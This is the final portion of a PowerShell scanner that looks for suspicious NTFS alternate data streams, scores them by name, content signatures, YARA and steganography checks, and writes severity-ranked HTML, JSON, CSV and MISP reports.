    $ph = Invoke-PersistCheck
    if ($ph.Count -eq 0) { Write-Good 'No ADS-referencing persistence found.' }
    else {
        Write-Bad ("{0} persistence hit(s):" -f $ph.Count)
        foreach ($h in $ph) {
            Write-Host ''
            Write-Host ("  [{0}] {1}" -f $h.Type, $h.Location) -ForegroundColor Red
            Write-Host ("     Name  : {0}" -f $h.Name) -ForegroundColor Yellow
            Write-Host ("     Value : {0}" -f $h.Value) -ForegroundColor Gray
            Write-Host ("     Reason: {0}" -f $h.Reason) -ForegroundColor Gray
        }
        $pOut = Join-Path $script:OutDir ("persist_" + (Get-Date -Format 'yyyyMMdd_HHmmss') + '.json')
        $ph | ConvertTo-Json -Depth 4 | Set-Content -LiteralPath $pOut -Encoding UTF8
        Write-Info "Manifest: $pOut"
    }
    return
}

if ($Mft) {
    if (-not $isAdmin) { Write-Bad 'MFT raw scan requires Administrator.'; return }
    if (-not ('AdsMftV5' -as [type])) { Write-Bad 'AdsMftV5 class not loaded.'; return }
    $drives = @()
    foreach ($d in [System.IO.DriveInfo]::GetDrives()) { if ($d.DriveType -eq 'Fixed' -and $d.IsReady) { $drives += $d.Name.TrimEnd('\') } }
    if ($drives.Count -eq 0) { Write-Bad 'No fixed drives.'; return }
    $mft = Invoke-MftScan -Drives $drives
    Write-Good ("MFT returned {0} named `$DATA streams." -f $mft.Count)
    $mftOut = Join-Path $script:OutDir ("mft_" + (Get-Date -Format 'yyyyMMdd_HHmmss') + '.csv')
    $mft | Export-Csv -LiteralPath $mftOut -NoTypeInformation -Encoding UTF8
    Write-Good "MFT CSV: $mftOut"
    return
}

if ($Watch -gt 0) {
    $roots = if ($Path) { $Path } else { @() }
    Invoke-Watch -Seconds $Watch -Roots $roots
    return
}

if ($SelfTest) {
    $ok = Invoke-SelfTest
    Write-Host ('-' * 68) -ForegroundColor DarkGray
    if ($ok) { Write-Good 'SELF-TEST PASSED.' } else { Write-Bad 'SELF-TEST FAILED.' }
    return
}

# ---- Default scan ----
if (-not $isAdmin -and -not $NoElevate -and -not $Path -and $PSCommandPath -and [Environment]::UserInteractive) {
    Write-Warn 'Not running as Administrator: protected folders may be missing.'
    $ans = Read-Host 'Relaunch as Administrator for a COMPLETE scan? [Y/n]'
    if ($ans -eq '' -or $ans -match '^\s*y(es)?\s*$') {
        try {
            $argList = @('-NoProfile', '-NoExit', '-File', ('"{0}"' -f $PSCommandPath))
            if ($OutHtml) { $argList += @('-OutHtml', ('"{0}"' -f $OutHtml)) }
            if ($NoOpen) { $argList += '-NoOpen' }
            if ($PSBoundParameters.ContainsKey('MaxThreads')) { $argList += @('-MaxThreads', [string]$MaxThreads) }
            if ($Format -ne 'Html') { $argList += @('-Format', $Format) }
            if ($Deobf) { $argList += '-Deobf' }
            if ($Yara) { $argList += @('-Yara', ('"{0}"' -f $Yara)) }
            if ($Extract) { $argList += @('-Extract', ('"{0}"' -f $Extract)) }
            if ($Ioc) { $argList += @('-Ioc', ('"{0}"' -f $Ioc)) }
            if ($Web) { $argList += '-Web' }
            Start-Process -FilePath (Get-Process -Id $PID).Path -Verb RunAs -ArgumentList $argList -ErrorAction Stop
            Write-Info 'Elevated scan window opened - you can close this one.'
            return
        } catch { Write-Warn 'Elevation cancelled - continuing limited.' }
    }
}

$targets = @()
if ($Path) { foreach ($p in $Path) { $full = $PSCmdlet.GetUnresolvedProviderPathFromPSPath($p); if (Test-Path -LiteralPath $full -PathType Container) { $targets += $full } } }
else { $targets = @(Get-ScanTargets) }
if ($targets.Count -eq 0) { Write-Bad 'Nothing to scan.'; return }

Write-Info ('Targets: ' + ($targets -join '   '))
Write-Info 'Scanning...'

[AdsScanner]::Start($targets, [Math]::Min($MaxThreads, [Math]::Max(2, [Environment]::ProcessorCount)))
while (-not [AdsScanner]::Done) { Start-Sleep -Milliseconds 250 }
$raw = [AdsScanner]::GetFindings()

$findings = New-Object 'System.Collections.Generic.List[object]'
$benignCount = 0
$benignNames = @{}
foreach ($f in $raw) {
    $head = $null; if ($f.Size -gt 0) { $head = [AdsScanner]::ReadHead($f.Path, $f.Stream, 65536) }
    $size = $f.Size; $path = $f.Path; $stream = $f.Stream
    $ev = New-Object 'System.Collections.Generic.List[object]'
    $add = { param($c, $w, $t) $ev.Add([PSCustomObject]@{ Category = $c; Weight = $w; Text = $t }) }
    $known = $null
    foreach ($k in $script:KnownStreams) { if ($stream -like $k.Pattern) { $known = $k; break } }
    if ($null -eq $known) { & $add 'name' 5 'non-standard stream name' }
    if ($stream -match $script:ExeNamePattern) { & $add 'name' 20 'stream name looks like executable' }
    if ($stream -match $script:SpoofPattern) { & $add 'spoof' 30 'spoofed stream name' }
    $sigName = $null; $isText = $false
    if ($head -and $head.Length -ge 4) {
        $pe = Get-PeState $head
        if ($pe -eq 'Valid') { $sigName = 'PE executable'; & $add 'content' 60 'valid PE header' }
        if (-not $sigName) { foreach ($s in $script:Signatures) { if (Test-Magic $head $s.Magic) { $sigName = $s.Name; & $add 'content' $s.Weight ('is ' + $s.Name); break } } }
        $isText = ([AdsScanner]::PrintableRatio($head) -ge 0.85 -or [AdsScanner]::LooksUtf16($head))
        if ($isText) {
            $txt = Get-StreamText $head 16384
            $strong = @([regex]::Matches($txt, $script:StrongPattern) | ForEach-Object { $_.Value.ToLowerInvariant().Trim() } | Select-Object -Unique)
            if ($strong.Count -ge 2) { & $add 'behavior' 50 ('high-risk: ' + ($strong -join ', ')) }
            elseif ($strong.Count -eq 1) { & $add 'behavior' 30 ('high-risk: ' + $strong[0]) }
        }
        foreach ($y in (Invoke-YaraScan -Data $head -Text $(if ($isText) { Get-StreamText $head 16384 } else { '' }) -CustomPath $Yara)) {
            & $add 'yara' 40 ('YARA: ' + $y.Rule)
        }
        foreach ($s in (Get-StegVerdict -Data $head)) { & $add 'steg' 25 ('steg: ' + $s.Kind + ' (' + $s.Detail + ')') }
        if ($Deobf) {
            foreach ($d in (Invoke-DeobfPipeline -Data $head -Depth 0 -MaxDepth 3)) {
                if ($d.Bytes -and $d.Bytes.Length -ge 16) {
                    foreach ($y in (Invoke-YaraScan -Data $d.Bytes -Text ([Text.Encoding]::ASCII.GetString($d.Bytes)) -CustomPath $Yara)) {
                        & $add 'yara' 50 ('YARA after ' + $d.Encoding + ' decode: ' + $y.Rule)
                    }
                }
            }
        }
    }
    $score = [int](($ev | Measure-Object -Property Weight -Sum).Sum)
    if ($null -ne $known -and $score -eq 0) {
        $benignCount++
        if ($benignNames.ContainsKey($known.Pattern)) { $benignNames[$known.Pattern]++ } else { $benignNames[$known.Pattern] = 1 }
        continue
    }
    $cats = @($ev | Where-Object { $_.Weight -ge 10 } | ForEach-Object { $_.Category } | Select-Object -Unique)
    $sev = 'INFO'
    if ($score -ge 85 -and $cats.Count -ge 2) { $sev = 'CRITICAL' }
    elseif ($score -ge 55) { $sev = 'HIGH' }
    elseif ($score -ge 30) { $sev = 'MEDIUM' }
    elseif ($score -ge 10) { $sev = 'LOW' }
    $iocs = if ($isText) { Get-IocList -Text (Get-StreamText $head 16384) } else { $null }
    $findings.Add([PSCustomObject]@{
        Path = $path; Stream = $stream; Size = $size; Severity = $sev; Score = $score
        Reasons = @($ev | ForEach-Object { '[+{0}] {1}' -f $_.Weight, $_.Text })
        Preview = (Get-Preview $head $isText)
        Sha256 = $(if ($score -ge 55 -and $size -le 512MB) { [AdsScanner]::HashStream($path, $stream) } else { '' })
        Iocs = $iocs
    })
}
$sorted = @($findings | Sort-Object -Property @{ Expression = { $script:SevRank[$_.Severity] }; Descending = $true }, @{ Expression = 'Score'; Descending = $true })
$res = [PSCustomObject]@{
    Findings = $sorted; Files = [AdsScanner]::FilesScanned; Dirs = [AdsScanner]::DirsScanned
    TotalStreams = $raw.Count; EnumErrors = [AdsScanner]::EnumErrors; StreamErrors = [AdsScanner]::StreamErrors
    SkippedReparse = [AdsScanner]::SkippedReparse
    BenignCount = $benignCount; BenignNames = $benignNames
}
$counts = @{ CRITICAL = 0; HIGH = 0; MEDIUM = 0; LOW = 0; INFO = 0 }
foreach ($f in $sorted) { $counts[$f.Severity]++ }

Write-Host ''
Write-Host ('-' * 68) -ForegroundColor DarkGray
Write-Host ' SUMMARY' -ForegroundColor White
Write-Host ('  Scanned   : {0:N0} files, {1:N0} folders, {2:N0} streams' -f $res.Files, $res.Dirs, $res.TotalStreams) -ForegroundColor Gray
Write-Host ('  Benign    : {0:N0} known Windows/app streams verified' -f $res.BenignCount) -ForegroundColor Gray
Write-Host ('  Findings  : {0} CRITICAL, {1} HIGH, {2} MEDIUM, {3} LOW, {4} INFO' -f $counts.CRITICAL, $counts.HIGH, $counts.MEDIUM, $counts.LOW, $counts.INFO) -ForegroundColor Gray
if ($res.EnumErrors -gt 0) { Write-Warn ('  Coverage  : {0:N0} folder(s) not enumerated (run as Administrator for full coverage)' -f $res.EnumErrors) }
foreach ($f in ($sorted | Select-Object -First 30)) {
    Write-Host ('  [{0}] {1} : {2}' -f $f.Severity, (Limit-Text $f.Path 60), (Limit-Text $f.Stream 40)) -ForegroundColor $(if ($f.Severity -in 'CRITICAL','HIGH') { 'Red' } elseif ($f.Severity -eq 'MEDIUM') { 'Yellow' } else { 'Cyan' })
    if ($f.Reasons) { Write-Host ('      ' + (Format-Safe ($f.Reasons -join '; '))) -ForegroundColor DarkGray }
    if ($f.Sha256) { Write-Host ('      SHA-256: ' + $f.Sha256) -ForegroundColor DarkGray }
    if ($f.Preview) { Write-Host ('      Preview: ' + $f.Preview) -ForegroundColor DarkGray }
}

if ($Extract) {
    $ex = Invoke-ExtractStreams -Findings $sorted -OutDir $Extract
    Write-Good ("Extracted {0} streams -> {1}" -f $ex.Extracted, $ex.Manifest)
}

if ($Ioc) {
    $p = Write-IocJson -Findings $sorted -OutPath $Ioc
    Write-Good "IOC JSON: $p"
}

$ts = Get-Date -Format 'yyyyMMdd_HHmmss'
if ($OutHtml) {
    try {
        $p = New-HtmlReport -Result $res -OutPath $OutHtml -Targets $targets -IsAdmin $isAdmin
        Write-Good "HTML report: $p"
        if (-not $NoOpen) { try { Start-Process -FilePath $p } catch { } }
    } catch { Write-Warn "HTML failed: $($_.Exception.Message)" }
}
if ($Format -in 'Html','All') {
    $hp = Join-Path $script:OutDir ("ADS_Report_$ts.html")
    try {
        $hp = New-HtmlReport -Result $res -OutPath $hp -Targets $targets -IsAdmin $isAdmin
        Write-Good "HTML: $hp"
        if ($Format -eq 'Html' -and -not $NoOpen) { try { Start-Process -FilePath $hp } catch { } }
    } catch { Write-Warn "HTML failed: $($_.Exception.Message)" }
}
if ($Format -in 'Json','All') {
    $jp = New-JsonReport -Result $res -OutPath (Join-Path $script:OutDir ("ADS_Report_$ts.json"))
    Write-Good "JSON: $jp"
}
if ($Format -in 'Csv','All') {
    $cp = New-CsvReport -Result $res -OutPath (Join-Path $script:OutDir ("ADS_Report_$ts.csv"))
    Write-Good "CSV: $cp"
}
if ($Format -in 'Misp','All') {
    $mp = New-MispReport -Result $res -OutPath (Join-Path $script:OutDir ("ADS_Report_$ts.misp.json"))
    Write-Good "MISP: $mp"
}

if ($Web) { Start-WebUI -Result $res -Port $WebPort }
Write-Host ''
Write-Host ('-' * 68) -ForegroundColor DarkGray
Write-Host 'Scan complete.' -ForegroundColor White
